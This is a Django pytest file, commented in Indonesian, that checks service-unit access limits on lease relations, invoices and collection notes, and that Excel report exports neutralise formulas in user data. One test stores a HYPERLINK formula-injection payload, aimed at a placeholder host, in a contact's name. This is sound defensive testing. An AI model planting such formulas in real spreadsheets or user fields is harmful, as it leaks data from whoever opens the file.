"""Penulisan data turunan sewa dibatasi ke unit layanan sewanya.

Mencakup relasi sewa, perubahan faktur (sewa tujuan, faktur tertaut, dan
baris turunan), catatan penagihan yang merujuk faktur, serta ekspor laporan
Excel yang tidak boleh menjalankan rumus dari data pengguna.
"""

import datetime
import io
import json
import re
import zipfile
from decimal import Decimal

import pytest
from django.contrib.auth.models import Group, Permission
from django.core.management import call_command
from django.core.serializers.json import DjangoJSONEncoder
from django.urls import reverse
from rest_framework.test import APIClient

from leasing.enums import ContactType, InvoiceType, TenantContactType
from leasing.models import Invoice, RelatedLease
from leasing.models.invoice import InvoiceRow
from users.models import User
from utils.group_permissions import UserGroup

pytestmark = pytest.mark.django_db


def _json(data):
    return json.dumps(data, cls=DjangoJSONEncoder)


@pytest.fixture
def groups(db):
    for group in UserGroup:
        Group.objects.get_or_create(
            pk=group.value, defaults={"name": group.name.title()}
        )
    call_command("set_group_model_permissions", verbosity=0, stdout=io.StringIO())


@pytest.fixture
def billing(
    client,
    user_factory,
    service_unit_factory,
    lease_factory,
    contact_factory,
    receivable_type_factory,
):
    unit_a = service_unit_factory(name="Unit A")
    unit_b = service_unit_factory(name="Unit B")
    receivable = receivable_type_factory(service_unit=unit_a, name="Sewa")
    user = user_factory(username="petugas_a")
    user.service_units.add(unit_a)
    user.user_permissions.add(
        *Permission.objects.filter(content_type__app_label="leasing")
    )
    client.force_login(user)
    lease_a = lease_factory(service_unit=unit_a, start_date="2020-01-01")
    lease_b = lease_factory(service_unit=unit_b, start_date="2020-01-01")
    contact = contact_factory(
        first_name="Uji",
        last_name="Kontak",
        type=ContactType.PERSON,
        service_unit=unit_a,
    )

    def invoice(lease, unit, amount):
        return Invoice.objects.create(
            due_date="2026-12-01",
            state="open",
            lease=lease,
            type=InvoiceType.CHARGE,
            total_amount=Decimal(amount),
            billed_amount=Decimal(amount),
            outstanding_amount=Decimal(amount),
            recipient=contact,
            service_unit=unit,
        )

    invoice_a = invoice(lease_a, unit_a, 10)
    invoice_b = invoice(lease_b, unit_b, 500)
    row_b = InvoiceRow.objects.create(
        invoice=invoice_b, receivable_type=receivable, amount=Decimal(500)
    )
    return {
        "receivable": receivable,
        "lease_a": lease_a,
        "lease_b": lease_b,
        "invoice_a": invoice_a,
        "invoice_b": invoice_b,
        "row_b": row_b,
    }


def test_related_lease_write_requires_unit_of_both_leases(
    groups, service_unit_factory, lease_factory
):
    unit_a = service_unit_factory(name="A")
    unit_b = service_unit_factory(name="B")
    lease_1 = lease_factory(service_unit=unit_a)
    lease_2 = lease_factory(service_unit=unit_a)
    lease_3 = lease_factory(service_unit=unit_b)

    def officer(name, unit):
        user = User.objects.create_user(username=name, password="x")
        user.groups.add(Group.objects.get(pk=UserGroup.SYOTTAJA))
        user.service_units.add(unit)
        client = APIClient()
        client.force_authenticate(User.objects.get(pk=user.pk))
        return client

    outsider = officer("petugas_b", unit_b)
    insider = officer("petugas_a", unit_a)
    payload = {"from_lease": lease_1.pk, "to_lease": lease_2.pk}

    response = outsider.post("/v1/related_lease/", payload, format="json")
    assert response.status_code == 403, response.content
    assert not RelatedLease.objects.exists()

    # Menautkan sewa sendiri ke sewa unit lain juga ditolak.
    response = insider.post(
        "/v1/related_lease/",
        {"from_lease": lease_1.pk, "to_lease": lease_3.pk},
        format="json",
    )
    assert response.status_code == 403, response.content

    response = insider.post("/v1/related_lease/", payload, format="json")
    assert response.status_code == 201, response.content
    relation_id = response.json()["id"]

    response = outsider.delete(f"/v1/related_lease/{relation_id}/")
    assert response.status_code == 403, response.content
    assert RelatedLease.objects.filter(pk=relation_id).exists()

    response = insider.delete(f"/v1/related_lease/{relation_id}/")
    assert response.status_code == 204, response.content


def test_invoice_update_cannot_move_invoice_to_other_unit_lease(client, billing):
    url = reverse("v1:invoice-detail", kwargs={"pk": billing["invoice_a"].id})
    client.patch(
        url,
        _json({"lease": billing["lease_b"].id, "rows": []}),
        content_type="application/json",
    )
    billing["invoice_a"].refresh_from_db()
    assert billing["invoice_a"].lease_id == billing["lease_a"].id


def test_invoice_update_cannot_take_rows_of_other_invoice(client, billing):
    url = reverse("v1:invoice-detail", kwargs={"pk": billing["invoice_a"].id})
    response = client.patch(
        url,
        _json(
            {
                "rows": [
                    {
                        "id": billing["row_b"].id,
                        "receivable_type": billing["receivable"].id,
                        "amount": 1,
                    }
                ]
            }
        ),
        content_type="application/json",
    )
    assert response.status_code == 200, response.content
    billing["row_b"].refresh_from_db()
    assert billing["row_b"].invoice_id == billing["invoice_b"].id
    assert billing["row_b"].amount == Decimal(500)
    # Baris yang dikirim menjadi baris baru faktur A, bukan baris faktur B.
    assert list(billing["invoice_a"].rows.values_list("amount", flat=True)) == [
        Decimal(1)
    ]


def test_invoice_update_cannot_credit_invoice_of_other_lease(client, billing):
    url = reverse("v1:invoice-detail", kwargs={"pk": billing["invoice_a"].id})
    response = client.patch(
        url,
        _json({"credited_invoice": billing["invoice_b"].id}),
        content_type="application/json",
    )
    assert response.status_code == 400, response.content
    billing["invoice_a"].refresh_from_db()
    assert billing["invoice_a"].credited_invoice_id is None


def test_collection_note_cannot_reference_invoice_of_other_lease(client, billing):
    response = client.post(
        reverse("v1:collectionnote-list"),
        _json(
            {
                "lease": billing["lease_a"].id,
                "collection_stage": "payment_deferral",
                "invoices": [billing["invoice_b"].id],
                "postpone_date": "2030-01-01",
                "note": "uji",
            }
        ),
        content_type="application/json",
    )
    assert response.status_code == 400, response.content
    billing["invoice_b"].refresh_from_db()
    assert billing["invoice_b"].postpone_date is None

    # Faktur sewa sendiri tetap bisa ditunda.
    response = client.post(
        reverse("v1:collectionnote-list"),
        _json(
            {
                "lease": billing["lease_a"].id,
                "collection_stage": "payment_deferral",
                "invoices": [billing["invoice_a"].id],
                "postpone_date": "2030-01-01",
                "note": "uji",
            }
        ),
        content_type="application/json",
    )
    assert response.status_code == 201, response.content
    billing["invoice_a"].refresh_from_db()
    assert str(billing["invoice_a"].postpone_date) == "2030-01-01"


def test_report_xlsx_writes_user_text_as_text(
    groups, contact_factory, tenant_factory, tenant_contact_factory, lease_factory
):
    call_command("set_report_permissions", verbosity=0, stdout=io.StringIO())
    payload = '=HYPERLINK("http://contoh.invalid/?c="&A1,"Klik")'
    contact = contact_factory(first_name=payload, last_name="Uji")
    lease = lease_factory()
    tenant = tenant_factory(lease=lease)
    tenant_contact_factory(
        tenant=tenant,
        contact=contact,
        type=TenantContactType.TENANT,
        start_date=datetime.date(2024, 1, 1),
    )
    user = User.objects.create_user(username="pelapor", password="x")
    user.groups.add(Group.objects.get(pk=UserGroup.PAAKAYTTAJA))
    client = APIClient()
    client.force_authenticate(User.objects.get(pk=user.pk))

    response = client.get(
        "/v1/report/contact_rents/",
        {
            "start_date": "2025-01-01",
            "end_date": "2025-12-31",
            "contact_id": contact.pk,
            "format": "xlsx",
        },
    )
    assert response.status_code == 200
    sheet = (
        zipfile.ZipFile(io.BytesIO(response.content))
        .read("xl/worksheets/sheet1.xml")
        .decode()
    )
    assert not re.findall(r"<f>[^<]*HYPERLINK", sheet)


def test_report_sum_cells_stay_formulas():
    from xlsxwriter import Workbook  # noqa: F401  (pastikan pustaka tersedia)

    from leasing.report.excel import ExcelCell, SumCell, write_excel_cell
    from utils.spreadsheet import safe_workbook

    output = io.BytesIO()
    workbook = safe_workbook(output)
    worksheet = workbook.add_worksheet()
    text = ExcelCell(column=0, value="=1+1")
    total = SumCell(column=1, target_ranges=[(0, 1, 2, 1)])
    total.set_first_data_row_num(0)
    write_excel_cell(worksheet, 3, text, {})
    write_excel_cell(worksheet, 3, total, {})
    workbook.close()
    sheet = (
        zipfile.ZipFile(io.BytesIO(output.getvalue()))
        .read("xl/worksheets/sheet1.xml")
        .decode()
    )
    assert re.findall(r"<f>([^<]*)</f>", sheet) == ["SUM(B1:B3)"]
